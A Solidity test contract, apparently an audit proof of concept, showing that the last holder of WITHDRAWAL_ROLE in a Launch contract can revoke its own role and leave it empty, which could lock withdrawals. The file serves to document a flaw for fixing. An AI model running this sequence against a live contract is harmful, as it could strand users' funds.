// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupLaunchGroup();

        bytes32 withdrawalRole = launch.WITHDRAWAL_ROLE();
        address lastMember = testWithdrawalAddress;

        assertTrue(launch.hasRole(withdrawalRole, lastMember), "withdrawal address should have role");
        assertEq(launch.getRoleMemberCount(withdrawalRole), 1, "should be last member");

        _attacker(lastMember);

        vm.prank(lastMember);
        bool ok = _bypass(
            "last WITHDRAWAL_ROLE member removes itself",
            address(launch),
            abi.encodeCall(launch.revokeRole, (withdrawalRole, lastMember))
        );

        assertTrue(ok, "last withdrawal member could not remove itself");
        assertEq(launch.getRoleMemberCount(withdrawalRole), 0, "role should be empty");
    }
}

